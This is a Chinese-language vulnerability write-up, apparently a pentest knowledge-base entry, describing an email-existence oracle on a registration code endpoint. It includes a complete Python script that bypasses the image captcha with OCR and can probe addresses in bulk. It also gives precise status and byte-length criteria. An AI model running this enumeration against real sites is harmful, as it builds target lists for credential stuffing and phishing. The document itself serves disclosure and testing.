# 注册发码接口 email-code 双分支邮箱存在性 oracle

## 一、结论

`POST /api/auth/email-code`（`purpose=register`）对同一请求只改 `email` 时，返回两个稳定可区分分支：

| 分支 | HTTP | 字节数 | 响应体 |
|---|---|---|---|
| 邮箱已注册 | 400 | 57 B | `{"code":40000,"message":"该邮箱已注册","data":null}` |
| 邮箱未注册 | 200 | 51 B | `{"code":0,"message":"success","data":{"sent":true}}`（并真实发码） |

状态码 + 字节数 + 文案**三处同时分叉** → 可自动化判定任意邮箱是否已在站内注册。图形码闸门为 368x112 无噪点、无干扰线的 5 位字母数字 PNG，`ddddocr` 1.6.1 单次识别即可通过，因此整个 oracle 可无人值守批量跑。

**注意区分**：本条是「账号存在性 oracle」；图形码本身可被 OCR 的通用缺陷见 kb#27665（同一目标、同一 captcha、发码+注册双环绕过），不要重复记录为同一条。本条新增的是**双分支存在性判定**与精确的 400/57B vs 200/51B 判据。

## 二、前置条件

- 零账号 / 零 Cookie / 无需登录态；
- python3 + `ddddocr`（本例 1.6.1，`pip install ddddocr`）；
- 一个自控邮箱：已注册分支用自己已注册的账号，未注册分支用同域随机地址；**不要对任何第三方邮箱发码**；
- 串行 ≥2s；同一邮箱发码间隔 ≥60s（频控文案「验证码发送过于频繁，请 60 秒后再试」为 400/88B，与本条 400/57B 不同）；
- 必须直连（`--noproxy '*'` 或 `urllib`/`requests` 关闭代理）；Cloudflare 前置时带浏览器 UA 与同源 `Origin` / `Referer`。

## 三、复现脚本

```python
import base64, json, time, urllib.request, urllib.error, ddddocr

BASE = "https://<TARGET>"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
ocr = ddddocr.DdddOcr(show_ad=False)

def req(path, body=None):
    data = json.dumps(body).encode() if body is not None else None
    headers = {"User-Agent": UA, "Accept": "application/json"}
    if data:
        headers.update({"Content-Type": "application/json",
                        "Origin": BASE, "Referer": BASE + "/register"})
    r = urllib.request.Request(BASE + path, data=data,
                               method="POST" if data else "GET", headers=headers)
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()

def captcha():
    st, body = req("/api/auth/captcha?purpose=register")
    d = json.loads(body)["data"]
    return d["challengeId"], ocr.classification(base64.b64decode(d["imageBase64"]))

def probe(email):
    cid, ans = captcha()          # 每次必须新取图，challengeId 一次性
    st, body = req("/api/auth/email-code",
                   {"email": email, "purpose": "register",
                    "captchaChallengeId": cid, "captchaAnswer": ans})
    return st, len(body), body.decode()

for email in ["<已注册的自控邮箱>", "probe<随机串>@<同一邮箱域>"]:
    print(email, probe(email))
    time.sleep(2)
```

期望输出：

```
<已注册自控邮箱> 400 57 {"code":40000,"message":"该邮箱已注册","data":null}
probe<随机串>@<同一邮箱域> 200 51 {"code":0,"message":"success","data":{"sent":true}}
```

## 四、判据清单

1. **双分支三处同时分叉**：400 / 57 B /「该邮箱已注册」 vs 200 / 51 B / `success` + `sent:true`；
2. **除 email 与图形码外参数完全一致**（同 URL、同 `purpose=register`、同 UA、同 `Origin`/`Referer`），排除路径/参数差异；
3. **图形码阴性对照**：故意传错答案应回 400 + `40010`「验证码错误或已过期，请刷新后重试」——证明图形码闸门真实存在，且 57 B 分支不是图形码错误；
4. **频控分支排除**：频控为 400 / 88 B「验证码发送过于频繁，请 60 秒后再试」，与 oracle 的 400 / 57 B 不同，按字节数/文案排除；
5. 未注册分支真实发码（`sent:true` 且自控邮箱能收信）→ 证明请求确实进入业务层，不是仅接口受理。

## 五、常见失败原因

- **复用 challengeId**：图形码一次性且与答案强绑定，换邮箱必须重新取图；复用会回 40010，被误判成「已注册」或「接口异常」。
- **OCR 识别失败**：ddddocr 版本/字体差异会导致误识别；识别失败就换图重试，不要拿错误答案的 400 当 oracle。
- **频控误判**：同一邮箱 60s 内二次发码会回 400/88B「验证码发送过于频繁」，与 400/57B 不同；严格按状态码 + 字节数 + 文案三者一起判。
- **Cloudflare / 代理干扰**：被边缘质询时先确认 `GET /` 或 `GET /api/auth/captcha` 能稳定 200；统一直连并带浏览器 UA，必要时用 `--resolve` 钉源站。
- **目标策略差异**：若未注册邮箱也回「该邮箱已注册」，或两分支状态码/字节数一致，则 oracle 不成立（可能是邀请制/统一文案/不同注册策略）。
- **把 `purpose` 写错**：`purpose=register` 才走注册发码分支；`login`/`reset` 的文案与状态码不同，不能混用判据。
- **用量红线**：只对自己可控邮箱做验证；枚举真实用户邮箱属于越界，除非任务明确授权。

## 六、影响与边界

- 可批量判定「某邮箱是否已在本站注册」，为后续登录口令测试、找回密码链路、撞库/定向钓鱼提供目标清单；单条判定成本低（一次图形码 + 一次请求）。
- 定级 medium：不直接泄露账号资料，但把注册用户集合变成可枚举资源，且图形码闸门可被 OCR 自动化，实际可规模化。
- 证伪条件：若未注册邮箱也返回「该邮箱已注册」，或两分支状态码与字节数一致，则本判定不成立。